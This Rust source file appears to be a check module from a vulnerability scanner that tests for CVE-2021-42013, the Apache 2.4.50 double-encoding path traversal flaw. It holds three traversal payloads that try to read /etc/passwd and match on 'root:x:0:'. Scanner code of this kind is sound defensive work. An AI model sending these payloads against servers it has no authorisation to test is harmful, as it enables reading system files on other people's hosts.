use crate::checks::{probe_paths, Check, Meta, RunContext};
use crate::verdict::CheckResult;

pub struct ApacheDouble;

static META: Meta = Meta {
    id: "cve-2021-42013",
    cve: "CVE-2021-42013",
    title: "Apache HTTP Server 2.4.50 double encoding traversal",
    description: "Sends double-encoded traversal probes (....// and ..%252f) under /cgi-bin and /icons and looks for the passwd marker.",
};

fn paths() -> Vec<String> {
    vec![
        "/cgi-bin/....//....//....//....//etc/passwd".to_string(),
        "/icons/....//....//etc/passwd".to_string(),
        "/cgi-bin/..%252f..%252f..%252fetc/passwd".to_string(),
    ]
}

impl Check for ApacheDouble {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        probe_paths(ctx, &META, &paths(), &["root:x:0:"])
    }
}
